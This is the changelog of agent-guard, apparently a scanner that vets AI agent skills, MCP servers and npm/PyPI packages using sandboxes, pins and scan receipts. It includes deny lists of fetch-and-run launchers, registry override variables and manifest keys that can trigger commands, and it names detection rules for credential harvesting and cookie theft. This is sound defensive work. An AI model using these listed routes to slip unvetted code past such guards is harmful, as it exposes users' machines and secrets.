# Changelog

## 0.6.4 - 2026-12-02

### Security

- Package age (#48): `scan_mcp.py npm|pypi` and the npm/PyPI path of
  `scan_url.py` block a package first published less than 30 days ago (npm
  `time.created`, PyPI the earliest `upload_time_iso_8601` over all releases)
  (`scan_url.py` writes a BLOCK receipt that `--accept "<reason>"` can
  accept); the message
  names the age and the date from which a re-scan passes. The static and
  dynamic stages still run in full. An unreadable age (missing, without time
  zone, broken or in the future) is no verdict without a receipt; a BLOCK from
  the other stages still shows. `--no-dynamic` and `AGENT_GUARD_STATIC_ONLY=1`
  do not skip it.
- npm/PyPI scans: a registry that cannot be read (network error, broken
  connection, an answer that is not JSON) is now no verdict (exit 2) in
  `scan_mcp.py npm|pypi` and `scan_url.py`; before, it ended in a traceback
  with exit 1, which callers read as a finding. In a marketplace scan, a
  refusal inside one candidate (registry unreadable, version or hash mismatch)
  now ends only that candidate, so an earlier candidate's BLOCK still decides
  the exit code.

## 0.6.3 - 2026-11-30

### Security

- Dynamic analysis image (#30): built locally from the pinned
  package-analysis rel-38 source on Debian 13 (podman 5.4.2, netavark, crun).
  The Go modules are checked in (`scripts/dynamic_image/go.mod`, `go.sum`) and
  built with `-mod=readonly`. The dynamic sandbox keeps only what the npm and
  PyPI analysis needs: no PHP, Ruby, bun, Go, PowerShell or kubectl, and no APT
  repository with an unchecked key. Node.js comes from the digest-pinned
  official image (bookworm, glibc). npm runs install scripts only in the final
  sandbox image, never while it is built. Every build stops unless the base
  images carry the Debian, Ubuntu, Alpine and Node.js releases named in the
  pins. Sizes: analysis image 740 MB, dynamic sandbox 3.19 GB, static sandbox
  284 MB (before: 944 MB, 4.63 GB, 381 MB).
- Dynamic analysis storage (#30): one analysis at a time holds a
  lock on the cache volume and the state files, from the image build to the
  end of the analysis container; a second one waits up to
  `AGENT_GUARD_DYNAMIC_TIMEOUT` and then gives no verdict. After every build
  or cache hit, older `agent-guard-dynamic-analysis` images, the Docker copies
  of the inner sandbox images (they live on in the volume; keep the current
  ones with `AGENT_GUARD_KEEP_INNER_IMAGES=1` for an image scan), every other
  image in the volume and old state files are removed. A failed removal is
  reported and never changes the verdict. The state directory falls back to
  `XDG_STATE_HOME`, then `~/.local/state`, when `LOCALAPPDATA` is empty or
  relative.
- Dynamic analysis sandbox (#30): the inner sandbox images are
  taken by the podman IDs recorded at load time, no longer pulled from gcr.io;
  a missing or different ID stops before `analyze`. The sandbox network is an
  unmanaged netavark network on a bridge set up before `analyze`, with one
  nftables table of agent-guard's own: forward policy drop, no way to the
  host, IPv6, link-local/metadata, private, CGNAT, loopback, this-network,
  multicast or reserved addresses; the run stops unless the drop policy is in
  place. `runsc --version` must also exit 0. An install phase without a
  connection to its registry (host and port) gives no verdict instead of SAFE.
  The OpenSSF overlay is gone (no `gcr.io/ossf-malware-analysis` image is
  pulled any more). Disk: analysis image 740 MB, cache volume 2.5 GB; the old
  volume `agent-guard-dynamic-cache` is no longer read and can be removed.
- `check_image_pins.py` also reports newer patches and end of life of the
  dynamic analysis images' Debian, Go, Ubuntu, Alpine and Node.js lines and
  newer npm and AWS CLI releases; `--actionable` gives exit 1 only for what is
  due now ([UPDATE], [EOL]), not for releases still in their 7-day wait.

## 0.6.2 - 2026-11-28

### Security

- Version floors (`scripts/_pins.py`, `VERSION_FLOORS`): gVisor `runsc`
  20261116.0 (CVE-2026-95702), SkillSpector 2.13.7 and the `skills` CLI 1.9.0
  (VULN-16995). A version below its floor, or one that cannot be read, ends the
  scan with NO VERDICT instead of running an older tool. This is checked at run
  time: the dynamic analysis reads `runsc --version` inside the analysis image
  before `analyze` starts (only digits and dots count as readable), every
  SkillSpector verdict reads the version from the report (also budgeted
  campaign scans with `llm_scan.py`), and the `skills` CLI pin is checked
  before verification, even when a cached verification exists. The Cisco
  mcp-scanner keeps package version 4.8.7 across commits, so its floor is a
  commit: remote and sandbox scans read the installed commit from the uv tool
  environment (`direct_url.json`) and give NO VERDICT unless the `mcp-scanner`
  on PATH belongs to that environment and is the pinned commit; reasoning
  profiles and the VirusTotal helper run only the Python of that checked
  environment, never another `mcpscanner` the wrapper's Python can import; the
  integration tests check on GitHub that the pin is not older than the floor.
  Tests now fail when a pin drops below its floor.
- A skills lock entry that names the extracted archive path but not
  `sourceType: "local"` is now covered by its own test.

## 0.6.1 - 2026-11-28

### Security

- SkillSpector is pinned to the release v2.13.7 (`c323ad4`) instead of a main
  commit. v2.13.7 is the first release tag on main (v2.13.1 to v2.13.6 sit on
  a diverged branch), so it carries every fix of the previous pin `c816150` and adds #1148 (locked pyasn1,
  cryptography and pyjwt past published advisories), #1161 and a batch of
  parser corrections. It is still installed from Git, never from the PyPI name
  `skillspector`, which OSV lists as malware campaign MAL-2026-6561. The
  known-noise catalog moves to 2.13.7 with it.
- The Cisco mcp-scanner moves to main `8c3cae1` (19 Nov 2026, still package
  version 4.8.7), which adds #296, #308 (private key headers in
  `credential_harvesting`), #312 and #314.
- The dependency window `UV_EXCLUDE_NEWER` moves to 2026-11-20.
- The `skills` CLI moves from 1.7.0 to 1.9.0, for 1.7.5 (VULN-16995: skill
  symlinks were dereferenced outside the skill directory), 1.7.6 and 1.9.0
  (more symlinks confined) and 1.8.0 (install and remove no longer delete
  agent category directories or unmanaged files). GuardDog reports the same
  four findings as for 1.7.0, reviewed in
  `scripts/reviewed/skills-cli-1.9.0.json`.
- Skill update staging (`scripts/_staging.py`, `update_skills.py`) now
  downloads the pinned commit archive (`archive/<sha>.zip`) itself and runs the
  pinned `skills` CLI only on that extracted local folder instead of passing
  `owner/repo#<sha>`. This avoids `git clone`, prevents the recursive
  `git submodule update` introduced in `skills` 1.8.0 from contacting arbitrary
  hosts before a verdict, and keeps the CLI from reaching machine `gh`/`git`
  logins. The lock check verifies `sourceType: "local"` against the extracted
  archive directory.
- Dynamic install analysis (`scripts/_dynamic.py`) now builds a thin local
  overlay on top of the digest-pinned OpenSSF `rel-38` analysis image that
  upgrades gVisor `runsc` from `20260216.0` to `release-20261116.0` from
  gVisor's signed APT repository, closing CVE-2026-95702 (VFS use-after-free in
  gVisor `< 20260831.0`). The inner sandbox images (`dynamic-analysis`,
  `static-analysis`) are no longer pulled by the moving `:latest` tag: each run
  pulls them by their pinned `rel-38` digests, tags them locally and starts
  `analyze -nopull`.
  `scripts/check_image_pins.py` also tracks new `google/gvisor` releases under
  the 7-day age rule.

### Known limitations

- The dynamic install analysis still runs on the OpenSSF package-analysis base
  image of 2026-05-20 (`rel-38`, Ubuntu 22.04, pinned by digest). While gVisor
  `runsc` is now upgraded to `release-20261116.0`, `govulncheck`
  (`-mode=binary`) still reports known vulnerabilities in `analyze` (34) and
  `podman` 3.4.4 (116) outside the gVisor boundary. Input from the analysed
  package reaches only the packet decoders of `analyze` (gopacket); their worst
  case is an out-of-memory abort, which gives NO VERDICT, never a false SAFE.
  Ubuntu 22.04 standard support ends in April 2027. Replacing `podman` or moving to a slim
  own build is tracked in #30.

## 0.6.0 - 2026-11-27

### Security

- Programs and Python modules no longer load from the working directory
  (CWE-427). On Windows `shutil.which` and
  `CreateProcess` searched it first, and an empty or drive-relative PATH entry
  (`;;`, `C:`) pointed there even with `NoDefaultCurrentDirectoryInExePath`
  set, so a planted `uv.exe`, `node.bat` or `docker.exe` ran with the
  scanner's rights. Programs are now looked up only in absolute PATH entries
  (on Windows with a drive letter or UNC share, so `\Tools` does not count;
  PATHEXT applied the same way on every supported Python, `scripts/_exe.py`); every wrapper starts with such a PATH and the switch
  set, which the scanners and their child processes inherit; the reduced,
  credential-free environment of npm, uv, the `skills` CLI and the
  `[mcp] register` command sets both again instead of dropping the switch. The
  `mcpscanner`, VirusTotal and `llm_check.py --probe` helpers run isolated
  (`-I`), so a `mcpscanner.py`, `json.py` or `litellm.py` in the working
  directory is not imported. `audit_installed.py --execute` runs its own
  scripts with the current Python instead of `python scripts/...` from the
  working directory, and refuses any other command (exit 2).

- The MCP sandbox image no longer takes Node from Debian (end-of-life Node 20)
  or an unpinned `python:3.12-slim` and `pip install uv`. It is built from
  official images pinned by digest: Node 26.13.1, Python 3.14.10, uv 0.13.9.
  `tests/test_sandbox_image.py` builds the image and checks each version.
- A sandbox scan of a package whose `engines.node` / `requires-python` the
  sandbox runtime does not satisfy is NO VERDICT: npm used to warn
  (`EBADENGINE`) and run it anyway, so a scan on the wrong runtime looked
  normal. `NPM_CONFIG_ENGINE_STRICT=true` stops npm for dependencies the
  pre-check cannot see. Another runtime line than on this machine prints a
  `[WARN]`.
- `check_image_pins.py` also reports new uv releases, new Node.js/Python
  patches of the pinned sandbox lines and `[EOL]` when a line has ended or
  ends within 90 days.
- Local MCP servers no longer run through `npx`/`uvx`, which pin only the top
  package and resolve the rest of the tree again at every start, unchecked
  (#48). The locked `mcp-npm`, `mcp-pypi` and `mcp-git` installers give
  each server its own directory under `[mcp] install_dir` with
  an exact pin and a lockfile: resolved without lifecycle scripts or builds
  under a 7-day age policy by default, with every entry checked against OSV,
  GitHub advisories, its age and its registry hash, built in a staging
  directory and swapped in only when every step passed. Agents start
  `node <bin>` or `uv run --project <tree> --locked`. An advisory without a fast-lane fix is exit 1;
  anything unchecked or too young is exit 2 and the installed tree stays.
  Locked trees never update themselves: run `mcp-audit` regularly.
- Locked MCP installs restore the previous tree if finishing fails or is
  interrupted. Unreadable Python entry-point metadata gives exit 2.
- Invalid fast-lane dependency names in pins or age exemptions stop the
  rebuild with exit 2 before invoking npm or uv on the rebuilt tree.
- Scan receipts bind an install to the scanned archive: `scan_url.py` records
  each SAFE or BLOCK verdict with the archive hash (npm tarball and its
  integrity, the pure PyPI wheel, the GitHub ZIP), and the locked installers
  run only for a version with a receipt; a BLOCK needs `--accept "<reason>"`
  for exactly that version. A receipt records the scan mode; one from a
  static-only scan (`AGENT_GUARD_STATIC_ONLY=1`) counts only for an install
  under the same setting (else exit 2), so a later normal install cannot
  inherit a verdict reached without LLM and dynamic analysis. PyPI scans now check the pure wheel that
  `uv sync` installs instead of the sdist when the release has exactly one;
  npm tarballs are verified against their registry integrity.
- `mcp-git` additionally requires the commit to meet the age policy on the
  default branch and pins the build tools from `[build-system]` with their
  hashes and checks them. uv builds with `require-build-hashes` and without
  its cache, so a backend that asks for further build tools at build time
  (`get_requires_for_build_wheel`, e.g. `setup_requires`) is refused with
  exit 2; this needs uv 0.13.0 or newer.
  Offers after GitHub subdirectory scans retain the subdirectory in the
  install URL and read metadata from that directory. The scan and its receipt
  always cover the whole repository at the commit, since uv builds from the
  whole checkout; a repository with Git submodules (`.gitmodules`) gets no
  verdict, because the GitHub archive lacks them while uv checks them out.
  Without a receipt, `mcp-git` prints the scan command for the repository
  root with `--kind mcp-source`, so the scan writes the receipt it asks for.
- The host Python version probe of the sandbox runtime check runs isolated
  (`-I`) in an empty directory, so a `platform.py` in the working directory
  is not imported.
- Locked MCP installers accept `--min-age-days` for the normal waiting period
  and `--trusted-days` for the top package of a same-repository npm update
  with verified provenance. The default waits are 7 and 2 days. Git applies
  only the normal wait and reports that the trusted period and fast-lane
  switch have no effect.
- npm and PyPI can rebuild with pinned fast-lane fixes for critical, high
  or CISA KEV advisories. Each fix needs a SAFE scan receipt, provenance
  continuity or explicit approval when provenance is missing, and a
  fully checked rebuilt lockfile. npm needs 11.17 or later for the fast
  lane. Use `--no-fast-lane` to disable rebuilds. `--json` reports missing
  npm or PyPI receipts in `needs_scan`.
- `check_lock.py` judges npm lockfiles, uv lockfiles and hashed requirements.
  It can also check advisories for one exact npm or PyPI version without
  checking age.
- `install_skill.py mcp-audit` checks installed lockfiles for advisories
  without age or receipt checks. It reports every advisory as a finding and
  leaves the trees untouched. If the install directory is missing, it
  reports that nothing was audited (JSON `note`) and exits 0.
- `install_skill.py mcp` refuses ad-hoc launchers (`npx`, `uvx`, `bunx`,
  `pipx run`, `uv tool run`, `uv run --with*`, `pnpm dlx`, `yarn dlx`, …) with
  exit 2, including launches through common shells or `env` and leading
  launcher options. `scan_url.py` offers only the locked installers; when
  the installer refuses a confirmed install, the scan ends with the
  installer's exit code instead of the scan's 0.

### Added

- `[mcp] register`: hand a finished locked install to your own command
  (argv, no shell, no credentials in its environment) instead of writing
  agent configs, and `install_skill.py mcp-register <tree>` to repeat a
  failed handoff, only for a tree directly under `[mcp] install_dir` (a
  foreign folder with its own `agent-guard-register.json` is refused, exit 2).
  `--secret NAME` names keys a server needs (names only,
  never values).
- Registration failures after a successful locked install, including invalid
  agent JSON, report "installed but not registered" and exit 2 in text and
  JSON. The installed tree stays in place.

### Changed

- `mcp-npm`, `mcp-pypi` and `mcp-git --dry-run` now resolve the tree in a
  temporary folder and run the real lockfile check: a finding refuses with the
  install's exit code and package names, a clean check lists every dependency.
  Before, the dry run only announced the check. It still runs no `npm ci` or
  `uv sync` and writes nothing under `[mcp] install_dir`.
- `run_all_tests.py` stops before the first test group (exit 2) when neither
  `GITHUB_TOKEN` nor `GH_TOKEN` is set: the integration tests need more GitHub
  API calls than the 60 per hour without a token, so the run failed only at
  the end with HTTP 403.
- `mcp-pypi` and `mcp-git` need Python 3.11 or newer; `mcp-npm` needs npm
  11.10 or newer.
- The README no longer calls macOS and Linux fully supported: the test suite
  has only been run on Windows x64, so macOS, Linux and Windows on ARM64 are
  marked untested until a CI covers them.

- SkillSpector is pinned to main `c816150` (14 Nov 2026, package version
  2.12.0), the newest main push at least 7 days old. It adds #1077, #1092,
  #1027, #1087, #1095 (langgraph past GHSA-3fx2-cqw9-xr3c), #980 and #1123.
  The 2.13.5 / 2.13.6 release tags still sit on a separate branch without
  most main fixes, so the pin stays on main. The dependency window
  `UV_EXCLUDE_NEWER` moves to 2026-11-15.
- Budgeted API scans (`llm_scan.py`): since SkillSpector #980 an
  unrecognized chat model is counted in UTF-8 bytes against the analyzer's
  token budget, so every prompt of the budget adapter missed it and no batch
  was sent. The adapter now hands SkillSpector the ledger's own estimate
  (UTF-8 bytes / 3); the ledger still stops any request above the profile's
  input limit, and nothing is truncated.

## 0.5.2 - 2026-11-15

0.5.1 was merged but never published as a release. 0.5.2 is the first
release since 0.5.0 and also carries the 0.5.1 changes listed below.

### Security

- The Cisco mcp-scanner is pinned to a commit on its official main branch
  (`9ff8fc8`, 4.8.7) instead of the latest PyPI release, and the setup
  installs it with `litellm>=1.106.5,!=1.107.0`. The PyPI release 4.8.7 still
  pins litellm 1.93.2 with published advisories; main accepts newer ones.
  Setup no longer runs `uv tool upgrade`; every run installs both scanners
  with `uv tool install --force`, which also re-pins an existing install.
- Every `uv tool install` in `setup.sh` / `setup.ps1` (SkillSpector and
  Cisco) resolves dependencies with a fixed `--exclude-newer` date
  (`UV_EXCLUDE_NEWER` in `scripts/_pins.py`). A pinned commit fixes the
  scanner code but not its dependencies, so a fresh setup could otherwise pull
  a package uploaded minutes earlier. Both scripts stop when an install
  fails (`setup.ps1` used to report success) and say that a previous install
  is still in place and not the pinned version.
- GuardDog and malcontent images are pinned by digest (GuardDog 3.2.0,
  malcontent 1.28.1) instead of `:latest` with `--pull=always`. A changed
  upstream image no longer runs in the scan gate unreviewed; an unavailable
  digest gives no verdict. The undocumented overrides
  `AGENT_GUARD_GUARDDOG_IMAGE` / `AGENT_GUARD_MALCONTENT_IMAGE` are gone.
- New `scripts/check_image_pins.py` reports newer GuardDog and malcontent
  releases and when the 7-day wait allows pinning them, and finds the
  malcontent build to pin.

### Changed

- The default scan cap (`AGENT_GUARD_SCAN_TIMEOUT`) is 1200 s instead of
  600 s. The SkillSpector workflow budget follows it (cap minus 60 s, now
  1140 s) and no longer undercuts SkillSpector's own 1080 s default. With
  540 s, large skills scanned through a CLI provider (OpenCode, Claude CLI)
  regularly ended in "shared runtime limit reached" and NO VERDICT, worst in
  scheduled runs at below-normal priority.
- `update_skills.py` can keep a single skill as an own version
  (`skills[NAME].own`) while the other skills of its source keep updating;
  before, only a whole source could be paused as own. Own versions report
  their upstream `base` commit and `paths`, so newer upstream work can be
  flagged for a manual comparison instead of the fork going stale silently.
- agent-guard no longer rechecks YARA matches with its own corrected rules
  (`_yara_recheck.py`, `scripts/triage/yara_corrections.*`). Its only
  correction, for `info_stealer`, is upstream since #752 and was bound to the
  old rule text, so it no longer applied. Every YARA match is hard evidence.
- SkillSpector is pinned to NVIDIA main `e48d771` (still reports 2.12.0).
  Since `6d0b7c8` it adds #814 (command lines inside a word that spans lines
  are still checked), #848 (PowerShell host syntax no longer causes false
  shell parse limits), #916 (locked dependencies past published advisories),
  #1051 (LLM batch admission shared across analyzers, against "shared runtime
  limit reached" on large skills) and #1048. Malformed LLM answers get a
  bounded field-by-field recovery; an unfinished recovery counts as a partial
  inspection and still gives no verdict. Before that it added #752 (the upstream `info_stealer` rule needs a browser cookie-store
  path, so agent-guard's corrected copy of that rule no longer applies),
  #801 and #902 (JavaScript template literals and backticks or apostrophes in
  comments no longer cause false parser limits), #947, #952, #955, #957, #855 (CLI prompts stay under the input cap when large files are
  batched, so big skills such as REA get a complete LLM pass), #856, #882,
  #872, #929 and #949 (a local matcher timeout marks only that file partial
  instead of every later one).
  The 2.13.x release tags sit on a separate branch without these fixes.

### Fixed

- SkillSpector scans work on Windows again with the new pin. Since NVIDIA
  #798 SkillSpector refuses `--output` where it cannot open no-follow
  directory descriptors, which includes Windows. agent-guard now reads the
  JSON report from stdout on every platform; anything on stdout other than
  exactly one JSON object is still NO VERDICT, and the start of what came
  instead is shown (control characters escaped, each line quoted). The
  README's baseline example now uses `--output -`.

- The dynamic stage no longer blocks every npm and PyPI package with
  "connection to 8.8.8.8:53". The pinned OpenSSF image hard-codes
  `--dns=8.8.8.8 --dns=8.8.4.4` for its sandbox; port 53 on these two
  addresses now counts as the sandbox's resolver. The looked-up names are
  still judged.

- A source pause written by hand in `origins.json` no longer crashes
  `update_skills.py` when it lacks `skill` or `at`, or is just `true`; such a
  crash stopped the whole run before later sources were checked. The source
  stays paused (or reported as own version with `own`).

## 0.5.1 - 2026-10-25

### Security

- Earlier versions could report unchecked or partly checked cases as SAFE (exit 0). Upgrade recommended.
- Download names and GitHub subpaths are now confined to the scan directory.

### Changed

- The skill verdict accepts `metadata.llm_available` only when it is exactly
  `true`, as the triage already did. A string or number there (for example
  `"false"` or `1`) used to count as a completed AI analysis.
- A failed YARA recheck or parse-span locator (timeout, crash, bad output) now
  prints one `[WARN]` line with the reason. The findings still stay hard or
  open as before; only the silence is gone.
- `llm_scan.py` no longer loses the exit code SkillSpector returns after it
  wrote its report: a returned 1 or 2 (or anything that is not 0 or None)
  counts as a scanner error and never as a clean run.
- `install_skill.py` no longer ends with `[OK]` (exit 0) when the installed
  content is not what was scanned: extra files in the skills CLI copy or the
  synced copy, a changed file, a skill that is gone from the inbox path after
  the sync, and a failed or timed-out sync all give exit 2 and list the files.
  Nothing is deleted. The message says that the skill is already in place at
  the named location and must be reviewed or removed by hand (the sync, or the
  skills CLI, has made it live before the check runs). Without a `sync` command
  the skill is only published to the inbox, as before.
- Exit codes: 0 SAFE, 1 BLOCK, 2 NO VERDICT. Decide by the exit code, not the
  text: exit 2 may print as `[WARN]` or `[BLOCK]`. The skill-scan exit codes
  are documented correctly now: a single HIGH or CRITICAL finding alone gives
  exit 1.
- No SAFE without a completed AI analysis (any provider; only
  `metadata.llm_available` counts): the scan ends exit 2 "static only".
  Scheduled updates (`update_skills.py`) quarantine such cases and keep the
  old version active.
- `AGENT_GUARD_STATIC_ONLY=1` now means "static checking is deliberately
  enough": it disables the AI analysis and accepts a dynamic stage skipped
  with `--no-dynamic` (exit 0 instead of 2). It does not skip that stage by
  itself.
- `--no-dynamic` gives at least exit 2 unless `AGENT_GUARD_STATIC_ONLY=1`
  (`scan_url.py`, `scan_mcp.py`, `scan_cli.py`); a BLOCK from the static stage
  still wins (exit 1).
- `audit_installed.py` without `--execute` gives exit 2 (NOT EXECUTED) for
  every listed scan (with no skill or MCP server found there is nothing to
  scan, and the exit code is 0). Unreadable configs (including an `mcpServers`
  that is not an object) and entries whose source cannot be inferred give
  exit 2.
- `audit_installed.py` reads `uvx` and `npx` entries with one option table per
  launcher. `uvx -p/--python` is a Python version, never the package; `npx
  -p/--package` is the package, and two different ones give exit 2. The option
  check now runs before the `uvx --from git+https://github.com/...` shortcut.
  An entry is not inferable (exit 2) with `--with`/`-w`, `--with-editable`,
  `--with-requirements`, an index or find-links option (`--index`,
  `--default-index`, `-i`/`--index-url`, `--extra-index-url`, `-f`), `uvx`
  constraint, override, env-file, config-file, project or directory options,
  `npx --registry`, `--userconfig`, `-c`/`--call`, workspace and prefix
  options (also in `--opt=value` form), any option the tables do not know, or
  an index or registry variable in the entry's `env` (`UV_INDEX*`,
  `UV_FIND_LINKS`, `PIP_*INDEX_URL`, `PIP_FIND_LINKS`, `npm_config_*registry*`,
  `npm_config_userconfig`, `UV_NO_INDEX`, `UV_CONFIG_FILE`, `UV_PROJECT`,
  `UV_ENV_FILE`). The Codex `[mcp_servers.NAME.env]` table counts too. Repeated
  `-qq`/`-vv` are known `uvx` switches. Global `.npmrc`/`uv.toml` files are not
  read (documented limit).
- `audit_installed.py` reads the Codex config with `tomllib`. The old line
  parser cut multi-line `args` and `env` after the first line and lost an
  `[mcp_servers.NAME.env]` table placed before `[mcp_servers.NAME]`. Invalid
  TOML or a value of the wrong type gives exit 2.
- `audit_installed.py --tool X` with a tool that is not found on the machine
  gives exit 2 instead of "none detected" with exit 0.
- `AGENT_GUARD_DNS_RESOLVERS` (comma-separated IP addresses) names resolvers
  that count as the sandbox's own resolver on port 53 even when they are
  public addresses (Linux Docker bridges copy the host's DNS servers);
  otherwise only private resolver addresses are exempt. The exemption covers
  UDP queries, whose names are still judged. TCP to port 53 of such an address
  is a finding, and the OpenSSF stage exempts private addresses only (its
  socket records carry no protocol).
- OpenSSF package-analysis results: a completed phase without `Files`, `DNS`,
  `Sockets` or `Commands` (or with one of the wrong type) gives exit 2. The
  `execute` phase that ended in `error_analysis` is checked for the types of
  the lists it carries. An unexpected shape (an entry that is not an object,
  a changed schema) gives exit 2 with "could not be evaluated" instead of a
  crash with exit 1.
- `llm_scan.py`: click errors and any unexpected exception end with exit 2
  (`INCOMPLETE`), not with Python's exit 1. The dynamic-stage behaviour of
  `AGENT_GUARD_DNS_RESOLVERS` (a public resolver on port 53 is a finding there)
  is described in the README.
- The egress finding for a public DNS address says "(not listed in
  AGENT_GUARD_DNS_RESOLVERS)".
- Summary lines of `scan_skill.py --all` and `scan_url.py` (skill collection,
  marketplace candidates, catalog scan) print `NO VERDICT` instead of `BLOCK`
  when the worst exit code is 2.
- Hash-lookup results: an unseen hash, a suspicious-only file, a file skipped
  by the file limit, API errors and a missing, malformed or inconsistent
  summary give exit 2 instead of SAFE. Single-file checks in
  `scan_cli.py binary` no longer treat errors as clean.
- Directory hash lookups: an empty Cisco summary is SAFE only if agent-guard
  itself finds no checkable file. It counts the files Cisco would check
  without Cisco's path exclusions (dot directories, `__pycache__`, symlinks,
  no magic-byte library); more than Cisco looked at gives exit 2.
  A file whose type detection fails (the detection is run again, because Cisco
  swallows the error and calls the file text), an unreadable file, an unusable
  Cisco private API (`_should_scan_file` missing or failing) and a
  `file_magic` module that cannot be imported count every file. The helper
  marks each summary as `file` or `directory`; a directory summary without the
  count of checkable files, or a summary of unknown kind, gives exit 2 (it
  used to pass when `total_to_scan` was above zero).
- `scan_mcp.py` no longer reads its verdict from the stderr of the Cisco
  scanner (it is still printed), so a summary line forged there cannot add to
  or replace the real one. An incomplete or inconsistent hash-lookup summary
  gives exit 2.
- GuardDog and malcontent images run with `docker run --pull=always`, so
  their rules stay current. Offline means no verdict (exit 2), never SAFE.
- `scan_url.py`: a repo with no skill and no package manifest gives exit 2
  "unsupported repo layout" (no README-only check); so do skill collections
  with non-documentation files outside the skill folders and marketplace
  candidates skipped by `--max-candidates`.
- `scan_url.py --no-scan-candidates` on a catalog page with candidates gives
  exit 2 (a BLOCK of the listing text stays exit 1) and lists the candidates
  that were not scanned.
- `scan_url.py` skill collections: prompt and instruction files outside the
  skill folders (`CLAUDE.md`, `AGENTS.md`, `GEMINI.md`, `.cursorrules`,
  `.windsurfrules`, `.github/copilot-instructions.md`, and `.md`/`.txt`/`.rst`
  files under `commands`, `agents`, `prompts`, `rules`, `hooks`,
  `output-styles`, `.claude`, `.cursor`, `.codex`, `.gemini`, `.windsurf`,
  `.github/prompts`, `.github/instructions`) are no longer documentation and
  give exit 2. SVG stays documentation (agent-guard installs only skill
  folders, and agents do not execute SVG). `.gitmodules`, `.editorconfig` and
  extensionless `CHANGELOG`, `CHANGES`, `HISTORY`, `AUTHORS`, `CONTRIBUTORS`
  count as documentation. `.claude-plugin/marketplace.json` and `plugin.json`
  count as documentation only when they are valid JSON with metadata keys
  only; `hooks`, `mcpServers`, `lspServers`, `commands`, `agents`,
  `outputStyles` or any other key, duplicate keys or wrong types give exit 2,
  because those keys can make an agent run commands. A plugin `source` counts
  only as a string that starts with `./` and has no `..` part (a dict, URL,
  `github:` form or absolute path points at code that is not scanned); the same
  holds for `skills` entries and `metadata.pluginRoot`. Deeply nested JSON and
  any other error while checking a manifest mean "not documentation", never a
  crash with exit 1.
- `scan_url.py` skill collections, wider block list (no allow list, so normal
  collections keep their verdict): folders named `prompt(s)`, `command(s)`,
  `agent(s)`, `rule(s)`, `chatmodes`, `instructions`, `hooks`, `workflows`
  (any case), every dot folder except `.git`, `.github` except its issue,
  discussion and pull request templates, funding and similar files, and
  images; file names `agent.md`, `agents.md`, `claude.md`, `gemini.md`,
  `copilot-instructions.md`, `.clinerules`, `.cursorrules`, `.windsurfrules`
  and the suffixes `.prompt.md`, `.chatmode.md`, `.instructions.md` are not
  documentation. `.github/workflows/*.yml` held executable steps and counted as
  documentation before; it no longer does. Extensionless `LICENSE`,
  `CHANGELOG`, `HISTORY` and the like are documentation only when they do not
  start with `#!`.
- `scan_url.py` prints `[NO VERDICT]` instead of `[BLOCK]` for the exit-2 lines
  "no installable source", "candidate fetch failed" and "could not parse the
  install command".
- `scan_url.py` archives and repos: it no longer descends into a lone
  top-level folder when files sit next to it (an `install.sh` was never
  scanned).
- `scan_url.py` PyPI/npm page URLs with a version
  (`pypi.org/project/x/1.2.3/`, `npmjs.com/package/x/v/1.2.3`, also scoped)
  scan exactly that version instead of the newest one; a version that does not
  exist, or a URL tail that is not recognised, gives exit 2.
- The AI verifier never clears E1 to E5 (data exfiltration) or TT1, TT2 and
  TT4 (taint flows), the same as the P and AR rules: the text it judges comes
  from the code under review.
- Triage: a scanner block that rests only on the risk score or the
  recommendation, with no finding the triage can judge, is `unclear` instead
  of SAFE. The completeness check also runs when the wrapper exited 0, and a
  reference that matches several bundled files is settled only through the
  wrapper's reviewed baseline.
- With `--deep`, a missing or unknown malcontent risk level for any file gives
  exit 2 (`scan_cli.py`).
- `scan_mcp.py`: an `Incomplete items` line that is repeated or unreadable
  gives exit 2.
- `scan_url.py --kind catalog|markdown` on a repository or directory gives
  exit 2 instead of a README-only check; a skill collection without any skill
  gives exit 2.
- `SKILL.md` is recognised without regard to case. A raw file URL keeps its
  sanitized file name and is typed `markdown` (by `.md`/`.markdown`) or `file`,
  so a script is no longer scanned as README text. A GitHub subpath with `.`,
  `..`, backslash or colon segments, outside the archive, or missing gives
  exit 2. A download name that would leave the temp directory in `scan_cli.py`
  gives exit 2.
- Cooldown: a skill branch without activity entries is accepted only if the
  repository creation time proves it older than the cooldown; otherwise the
  update stops (FAILED).
- The `scan_cli.py` documentation no longer says a new or unknown binary
  passes unnoticed; it gives no verdict.
- `update_skills.py` blocks only the affected skill when an update scan
  returns `dangerous` or `unclear`, instead of automatically pausing every
  other skill from the same GitHub source; manual source pauses in
  `origins["sources"][source]["paused"]` remain supported.
- `_staging.settled_ref` follows GitHub's `Link` cursor (`after=...`) on
  `/repos/{owner}/{repo}/activity` instead of repeating page 1 with `&page=N`
  (#31).

## 0.5.0 - 2026-10-18

- **Post-release fix (#34, #33):** retain NO VERDICT update candidates and
  available scan reports for explicit manual accept/reject. Review items show
  the failure reason; repeated runs keep exit 2 without rescanning. Acceptance
  still requires a reason and an unchanged candidate hash, keeps a backup and
  records per-file approval. NO VERDICT is never automatically accepted.
- SkillSpector is pinned to a reviewed commit of NVIDIA main, `2404212`
  (package version still 2.12.0; includes #697, #704, #709, #737, #738, #779,
  #810 and the gemini ADC provider). #779 treats a command wrapper with no
  command as complete so a table cell like `| timeout |` no longer counts as a
  parser limit, and #810 keeps OpenCode's login plugins so the ChatGPT login
  works without a local workaround. The parser-span tests now use a dynamic
  `printf` substitution as their trigger. The pin moves to the release tag with
  SkillSpector 2.13.0.
- Remove the unused reviewed policy for skills CLI 1.5.26; distribution is
  pinned to 1.7.0 and keeps that version's reviewed findings.
- **New: `update_skills.py` -- scanned skill updates.** Installed skills are
  fetched by the pinned `skills` CLI in project mode into a throw-away
  directory, pinned to one commit (`owner/repo#<sha>`, recorded by the CLI as
  `ref`), compared with the installed copy and scanned only when they differ.
  Only SAFE replaces the installed version; the old one goes to `backup`. A
  BLOCK quarantines the new version with its report, pauses every skill from
  the same source and stays reported until `--accept` (with a reason),
  `--reject` or `--remove`. Accepted MEDIUM/LOW findings (rule + file) carry
  over to later versions of that skill; HIGH/CRITICAL never do. New skills use
  the same path (`--add NAME --source owner/repo`); `--import-lock` adopts the
  GitHub entries of the skills CLI's global lock. A changed project-lock format
  stops with an error instead of being guessed around.
- **LLM access paths.** SkillSpector's provider catalog now lives in
  `scripts/_providers.py` (CLI logins `claude`, `opencode`, `gemini`; API
  providers `anthropic`, `openai`, `openai_compatible`, `azure_openai`,
  `bedrock`, `gemini` through Google ADC, `nv_build`, `nv_inference`, `ollama`,
  `anthropic_proxy`) and drives profiles and the legacy environment resolution.
  Autodetection picks a key (`anthropic`, `openai`, `nv_build`) first, then a CLI
